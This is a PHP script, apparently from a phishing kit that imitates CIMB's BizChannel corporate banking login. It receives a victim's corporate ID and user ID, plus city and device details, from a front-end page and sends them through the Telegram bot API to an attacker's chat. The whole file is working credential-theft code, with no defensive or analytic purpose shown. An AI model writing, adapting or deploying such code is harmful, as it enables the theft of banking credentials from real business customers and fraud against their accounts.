<?php
header('Content-Type: text/html; charset=utf-8');
mb_internal_encoding('UTF-8');
mb_http_output('UTF-8');
session_start();
include "./send.php";

$json = file_get_contents("php://input");
$data = json_decode($json, true);

// Validasi JSON
if (!$data) {
    http_response_code(400);
    echo json_encode(["status" => "error", "message" => "Invalid JSON"]);
    exit;
}

// Ambil data yang dikirim JS
$corpId   = $data["bizCorpId"]   ?? "";
$userName = $data["bizUserName"] ?? "";
$kota     = $data["kota"]        ?? "";
$device   = $data["perangkat"]   ?? "";

// Cegah error markdown Telegram
$corpId   = str_replace(['*','_','`'], ['\*','\_','\`'], $corpId);
$userName = str_replace(['*','_','`'], ['\*','\_','\`'], $userName);
$kota     = str_replace(['*','_','`'], ['\*','\_','\`'], $kota);
$device   = str_replace(['*','_','`'], ['\*','\_','\`'], $device);

$message =
"*CIMB BIZCHANEL*\n\n" .
"*CORP ID* : $corpId\n" .
"*USER ID* : $userName\n\n" .
"*Kota* : $kota\n" .
"*Device* : $device";

$send = [
    'chat_id' => $telegram_id,
    'text' => $message,
    'parse_mode' => 'Markdown'
];

$ch = curl_init("https://api.telegram.org/bot{$id_bot}/sendMessage");
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_POSTFIELDS, $send);
$result = curl_exec($ch);
curl_close($ch);

echo json_encode(["status" => "success"]);
?>